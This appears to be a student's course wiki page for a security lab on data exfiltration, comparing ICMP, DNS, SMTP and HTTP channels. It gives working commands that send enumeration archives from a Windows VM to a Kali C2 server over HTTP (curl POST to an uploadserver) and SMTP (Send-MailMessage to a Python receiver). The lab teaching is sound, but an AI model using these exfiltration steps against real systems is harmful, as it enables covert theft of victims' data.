## [Main Doc😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-4-%E2%80%90-Staging-and-Exfiltration)

<img width="631" height="145" alt="image" src="https://github.com/user-attachments/assets/c5049554-5b38-41ff-99aa-4678b14e7207" />

***
# 🌹Background🌹 
Standard exfiltration over HTTP or Meterpreter's download channel can be detected by monitoring outbound connections to unusual ports or IPs. Non-standard protocol exfiltration hides data in traffic that firewalls and IDS systems typically allow.

**Common Non-Standard Exfiltration Methods:**

| Protocol | How It Works | Detection Difficulty | 
| -- | -- | -- | 
| ICMP | Data is encoded in the payload field of ping packets. Tools like ptunnel or icmpsh tunnel TCP traffic over ICMP. | High - many firewalls allow |  ICMP for network diagnostics | 
| DNS | Data is encoded in DNS queries (subdomain labels) or responses. Tools like dnscat2 or iodine create tunnels over DNS. | Medium - requires DNS traffic inspection to detect
| SMTP | Data is sent as email attachments or embedded in email bodies. | Low-Medium - email filtering may catch this
| HTTP/HTTPS | Data is hidden in HTTP headers, cookies, or POST bodies to look like normal web traffic. | Low - but harder to distinguish from legitimate web traffic |

# 🌲Your Task🌲
    1. Research two non-standard exfiltration methods (choose from ICMP, DNS, SMTP, or others)
    2. Set up the tools on your C2 server - the tools may already be on Kali like dnscat2
    3. Exfiltrate one of your archives from the Windows VM to your Kali server using each method
    4. Decompress the exfiltrated archive and verify the contents are readable by showing the contents of 1 file

## [🌹DNS Troubleshooting🌹](https://github.com/sophialevasseur/SEC-335/wiki/DNS-Exfiltration-Trouble-Shooting)


## 🌹HTTP🌹
### ⚡How do attackers use HTTP data exfiltration?⚡
* Attackers use HTTP data exfiltration to steal sensitive information from a compromised network by hiding stolen data inside standard, everyday web traffic.


### ⚡Kali⚡

* `sudo apt update && sudo apt install pipx -y`
<img width="357" height="182" alt="image" src="https://github.com/user-attachments/assets/f8c97039-6827-43b8-ba5d-8b2ee469b738" />

***

* `pipx install uploadserver`
* `cd ~/Desktop`
* `uploadserver 8080`
<img width="359" height="182" alt="image" src="https://github.com/user-attachments/assets/0d2714bd-1187-4e23-8ac1-efd0d327e537" />


### ⚡Windows⚡
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out.tar.gz"`
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_7z.zip"`
* `curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_pscompress.zip"`
* `curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_output.cab"`

<img width="703" height="163" alt="image" src="https://github.com/user-attachments/assets/d94b2e8a-9f91-43c6-868e-2c2a80845a08" />


### ⚡Kali⚡
* Make sure that the files are readable: 

<img width="597" height="141" alt="image" src="https://github.com/user-attachments/assets/76aa63ad-d268-4a30-81e3-0d82de8439b3" />

***

<img width="729" height="490" alt="image" src="https://github.com/user-attachments/assets/7fbae756-c837-4b8c-92e8-0910739e7b9e" />

## 🌹SMTP🌹 
### ⚡How do attackers use SMTP data exfiltration?⚡
* Attackers use Simple Mail Transfer Protocol AKA SMTP data exfiltration by packaging stolen files, keystrokes, or credentials into outgoing emails and sending them to an external, attacker-controlled inbox.

### ⚡Kali⚡ 
1. Install the SMTP server onto your system: 
   * `sudo apt update`
   * `sudo apt install python3-aiosmtpd -y`
<img width="643" height="287" alt="image" src="https://github.com/user-attachments/assets/8112351e-ba27-4322-88ca-7a0cc84801be" />


2. Paste the receiver script:
* vi smtp_receiver.py
   * [smtp_receiver.py](https://github.com/sophialevasseur/SEC-335/tree/main/Week%204)

3. Run the receiver script: 
   * `python3 /home/champuser/smtp_receiver.py`
<img width="578" height="223" alt="image" src="https://github.com/user-attachments/assets/13eb51d3-2c13-474e-9a4b-60ed134662fd" />

### ⚡Windows⚡ 
4. Send the attatchments as a ps1 file using PowerShell Send-MailMessage software: 
   * `Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\archives\enum_out.tar.gz","C:\temp\archives\enum_out_7z.zip","C:\temp\archives\enum_out_pscompress.zip","C:\temp\archives\enum_out.cab" -SmtpServer 10.0.17.49 -Port 25`
<img width="1032" height="210" alt="image" src="https://github.com/user-attachments/assets/8af7447d-02eb-44cf-9209-d05f838a0923" />


# Resources: 
* [Invisible Data Exfiltration Paths](https://www.threatngsecurity.com/glossary/invisible-data-exfiltration-paths)
* [What is DNS Data Exfiltration](https://www.akamai.com/glossary/what-is-dns-data-exfiltration)
* [DNS Tunneling In Action](https://www.youtube.com/watch?v=XKYFbwdka5U)
* [Command and Control – DNS](https://pentestlab.blog/tag/dnscat2/)